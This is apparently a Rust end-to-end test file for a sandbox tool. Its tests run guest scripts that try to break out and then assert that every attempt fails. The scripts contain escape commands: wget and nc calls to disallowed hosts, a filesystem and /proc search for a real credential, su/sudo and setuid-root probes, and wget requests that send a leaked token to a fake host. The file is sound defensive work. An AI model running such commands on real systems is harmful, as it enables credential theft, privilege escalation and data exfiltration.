//! Escape attempts: each test boots a session, tries to get out of the
//! sandbox from inside the guest, and checks that it didn't.
//!
//! The guest script prints `ESCAPED: <how>` for every way it got through, and
//! [`Sandbox::attempt`] adds a last line so a script that died halfway can't
//! pass.

use std::ffi::OsString;

use redan::fake_upstream::FakeUpstream;

use super::{AuditEvent, Sandbox};

/// The last line every attempt prints, so it's clear the script ran to the
/// end.
const DONE: &str = "attempt done";

impl Sandbox {
    /// Run `script` in a `test` image session started with `redan exec` and
    /// `args`, and assert that it ran to the end without printing
    /// `ESCAPED`. Returns the session's audit events.
    fn attempt(&self, args: &[&str], script: &str, env: &[(&str, OsString)]) -> Vec<AuditEvent> {
        let command = format!("{script} ; echo {DONE}");
        let mut full = vec!["exec", "--image", "test", "--timeout", "60"];
        full.extend(args);
        full.extend(["-c", &command]);
        let out = self.redan(&full, env);
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(
            stdout.contains(DONE) && !stdout.contains("ESCAPED"),
            "{}",
            self.explain(&out)
        );
        self.audit_events(&out)
    }
}

#[test]
fn guest_cannot_reach_a_host_nobody_allowed() {
    let sandbox = Sandbox::new("test");

    let events = sandbox.attempt(
        &[],
        "wget -q -T 10 -O /dev/null https://example.com/ && echo ESCAPED: https to example.com",
        &[],
    );

    assert!(
        events
            .iter()
            .any(|e| e.event == "reject" && e.host == "example.com" && e.reason == "not_allowed"),
        "{events:?}"
    );
}

#[test]
fn guest_cannot_use_ssh_to_a_host_nobody_allowed() {
    let sandbox = Sandbox::new("test");

    let events = sandbox.attempt(
        &[],
        "echo | nc -w 5 github.com 22 | grep -q SSH && echo ESCAPED: ssh banner from github.com",
        &[],
    );

    assert!(
        events
            .iter()
            .any(|e| e.event == "reject" && e.host == "github.com" && e.reason == "not_allowed"),
        "{events:?}"
    );
}

/// The guest gets a placeholder for each secret. The real value must not be
/// in any file it can read, nor in any process's environment or the kernel
/// command line.
#[test]
fn guest_cannot_find_a_real_credential() {
    let sandbox = Sandbox::new("test");

    // The script builds the value from two halves, so it isn't in its own
    // command line for the search to find.
    sandbox.attempt(
        &["--secret", "TOKEN=e2e-real-cred-7f3a:api.fake.test"],
        "R=e2e-real; R=$R-cred-7f3a; \
         find / \\( -path /proc -o -path /sys -o -path /dev \\) -prune -o -type f \
           -exec grep -l -e $R {} + | grep -q . && echo ESCAPED: real credential in a file; \
         cat /proc/[0-9]*/environ /proc/cmdline 2>/dev/null | grep -q -e $R \
           && echo ESCAPED: real credential in the environment; \
         test -n $TOKEN || echo ESCAPED: no placeholder to compare with",
        &[],
    );
}

/// Agent profiles run the agent as `dev`, and `dev` must not get root back.
/// `redan exec` runs as root, so the script makes `dev` and switches to it
/// first.
#[test]
fn guest_user_cannot_become_root() {
    let sandbox = Sandbox::new("test");

    sandbox.attempt(
        &[],
        "adduser -D dev 2>/dev/null; su dev -s /bin/sh -c ' \
           test $(id -u) = 0 && echo ESCAPED: started as root; \
           su root -c true </dev/null 2>/dev/null && echo ESCAPED: su; \
           sudo -n true 2>/dev/null && echo ESCAPED: sudo; \
           for f in $(find / -xdev -perm -4000 -user root -type f 2>/dev/null); do \
             echo ESCAPED: setuid-root file $f; \
           done; \
           test $(id -un) = dev || echo ESCAPED: never ran as dev'",
        &[],
    );
}

/// Every session boots the same image, so a write into it would reach
/// every later session in every project.
#[test]
fn guest_cannot_change_the_image() {
    let sandbox = Sandbox::new("test");
    let image = redan::image::image_path("test").unwrap();
    let probes = ["usr/bin/redan-escape-probe", "etc/redan-escape-probe"];

    sandbox.attempt(
        &[],
        "echo planted > /usr/bin/redan-escape-probe; echo planted > /etc/redan-escape-probe",
        &[],
    );

    let planted: Vec<&str> = probes
        .iter()
        .copied()
        .filter(|probe| image.join(probe).exists())
        .collect();
    for probe in &planted {
        let _ = std::fs::remove_file(image.join(probe));
    }
    assert!(
        planted.is_empty(),
        "the guest wrote into the image: {planted:?}"
    );
}

/// What one session leaves behind, anywhere outside a mounted project, is
/// gone for the next one.
#[test]
fn guest_cannot_see_the_previous_sessions_files() {
    let sandbox = Sandbox::new("test");
    let places = "/root/redan-leftover /tmp/redan-leftover /var/redan-leftover";

    sandbox.attempt(
        &[],
        &format!("for f in {places}; do echo left > $f; done"),
        &[],
    );
    sandbox.attempt(
        &[],
        &format!("for f in {places}; do test -e $f && echo ESCAPED: $f survived; done"),
        &[],
    );
}

/// libkrun's vsock device with TSI would send the guest's sockets through
/// the host's network stack, past the proxy. The guest has no vsock device
/// at all. Virtio device id 0x0013 is vsock.
#[test]
fn guest_has_no_vsock_device() {
    let sandbox = Sandbox::new("test");

    sandbox.attempt(
        &[],
        "grep -l 0x0013 /sys/bus/virtio/devices/*/device && echo ESCAPED: vsock device; \
         ls /sys/bus/virtio/devices/ | grep -q virtio || echo ESCAPED: no virtio devices to check",
        &[],
    );
}

/// The guest only gets placeholders, but if a real value ever leaked into
/// it, the proxy refuses to send that value to any host its secret isn't
/// bound to.
#[test]
fn guest_cannot_send_a_real_secret_to_another_host() {
    let sandbox = Sandbox::new("test");
    let upstream = FakeUpstream::start(&["api.fake.test", "other.fake.test"]).unwrap();
    let env = upstream.env(&sandbox.path("home")).unwrap();

    let events = sandbox.attempt(
        &[
            "--secret",
            "TOKEN=e2e-leaked-9c1d:api.fake.test",
            "--allow-host",
            "other.fake.test",
        ],
        "wget -q -O /dev/null --header X-Token:e2e-leaked-9c1d https://other.fake.test/ \
           && echo ESCAPED: real value sent in a header; \
         wget -q -O /dev/null https://other.fake.test/?t=e2e-leaked-9c1d \
           && echo ESCAPED: real value sent in the query",
        &env,
    );

    assert!(upstream.requests_for("other.fake.test").is_empty());
    assert!(
        events
            .iter()
            .any(|e| e.event == "reject" && e.reason == "secret_for_other_host"),
        "{events:?}"
    );
}
